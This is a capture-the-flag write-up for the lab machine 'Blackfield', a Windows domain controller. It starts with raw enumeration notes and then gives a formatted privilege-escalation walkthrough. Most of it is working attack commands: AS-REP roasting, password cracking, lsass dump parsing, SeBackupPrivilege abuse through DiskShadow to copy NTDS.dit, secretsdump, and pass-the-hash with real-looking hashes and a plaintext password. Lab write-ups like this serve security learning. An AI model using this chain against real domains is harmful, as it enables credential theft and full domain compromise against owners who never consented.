smbmap -u guest -H 10.10.10.192

smbclient -N \\\\10.10.10.192\\profiles$ -c ls | awk '{ print $1 }'

└─$ impacket-GetNPUsers -no-pass -usersfile users.txt -request -outputfile asreps.txt blackfield.local/ -dc-ip 10.129.2.177 

└─$ john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt 
└─$ bloodhound-python -d BLACKFIELD.LOCAL -c all -u support -p '#00^BlackKnight' -ns 10.129.2.177 --zip 
└─$ rpcclient -U blackfield/support 10.129.2.177
got lsass.zip 
pypykatz lsa minidump lsass.DMP

pypykatz lsa minidump lsass.DMP | grep 'NT:' | awk '{ print $2 }' | sort -u > hashes pypykatz lsa minidump lsass.DMP | grep 'Username:' | awk '{ print $2 }' | sort - u > users cme smb 10.10.10.192 -u users -H hashes

evil-winrm -i 10.10.10.192 -u svc_backup -H 9658d1d1dcd9250115e2205d9f48400d

---

# 🏴 Blackfield — PrivEsc Write-Up (SeBackupPrivilege → Domain Admin)

## Machine

- **Target:** Blackfield (DC)
    
- **OS:** Windows Server (AD DC)
    
- **User Compromised:** `svc_backup`
    
- **Privilege Escalation:** SeBackupPrivilege abuse → NTDS dump → Pass-the-hash
    

---

## Initial Foothold (context)

From previous exploitation:

- Gained shell as: `svc_backup`
    
- Group: **Backup Operators**
    
- Key Privilege:
    

```powershell
whoami /priv
```

> Confirmed: `SeBackupPrivilege = Enabled`

---

## Privilege Escalation Strategy

### Goal

Dump **NTDS.dit** + **SYSTEM hive**, extract Domain Admin NTLM hash, then PtH to Administrator.

### Why this works

Backup Operators can read protected system files via:

- Volume Shadow Copy
    
- Backup semantics (bypass file ACLs)
    

---

## Step 1 — Create Volume Shadow Copy (DiskShadow)

### Upload shadow script

```powershell
upload vss.dsh C:\ProgramData\vss.dsh
```

### Script content (`vss.dsh`)

```
set context persistent nowriters
set metadata c:\programdata\df.cab
set verbose on
add volume c: alias df
create
expose %df% z:
```

### Execute

```powershell
diskshadow /s C:\ProgramData\vss.dsh
```

### Verify

```powershell
dir Z:\
```

> Confirmed snapshot mounted as `Z:\`

---

## Step 2 — Load SeBackupPrivilege DLLs

### Upload DLLs

```powershell
upload SeBackupPrivilegeCmdLets.dll
upload SeBackupPrivilegeUtils.dll
```

### Import modules

```powershell
Import-Module .\SeBackupPrivilegeCmdLets.dll
Import-Module .\SeBackupPrivilegeUtils.dll
```

---

## Step 3 — Extract NTDS + SYSTEM from shadow

### Copy sensitive files using backup context

```powershell
Copy-FileSeBackupPrivilege Z:\Windows\NTDS\ntds.dit C:\Windows\Temp\NTDS.dit -Overwrite
Copy-FileSeBackupPrivilege Z:\Windows\System32\config\SYSTEM C:\Windows\Temp\SYSTEM -Overwrite
```

### Verify

```powershell
dir C:\Windows\Temp\NTDS.dit
dir C:\Windows\Temp\SYSTEM
```

---

## Step 4 — Exfiltrate to Kali

```powershell
download "C:\Windows\Temp\NTDS.dit"
download "C:\Windows\Temp\SYSTEM"
```

---

## Step 5 — Dump domain hashes

On Kali:

```bash
secretsdump.py -ntds NTDS.dit -system SYSTEM LOCAL
```

### Result (key line)

```
BLACKFIELD\Administrator:500:...:184fb5e5178480be64824d4cd53b99ee:::
```

---

## Step 6 — Pass-the-Hash (Domain Admin)

### Evil-WinRM (NT hash only)

```bash
evil-winrm -i <TARGET_IP> -u Administrator -H 184fb5e5178480be64824d4cd53b99ee
```

### Alt (WMI)

```bash
wmiexec.py -hashes :184fb5e5178480be64824d4cd53b99ee administrator@<TARGET_IP>
```

---

## Step 7 — Flag

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

✅ **Domain Admin achieved**

---

## Notes / Lessons Learned

- `SeBackupPrivilege` is equivalent to file system god-mode when paired with Volume Shadow Copy.
    
- SMB mounting from Evil-WinRM is unreliable; DiskShadow path avoids all remote share issues.
    
- Always prefer **local shadow copy** + offline parsing when dumping NTDS on DCs.
    

---

If you want, I can also generate:

- A **MITRE ATT&CK mapping**
    
- A **defensive remediation summary**
    
- A shorter “1-pager” version
    
- A Obsidian template with callouts and tags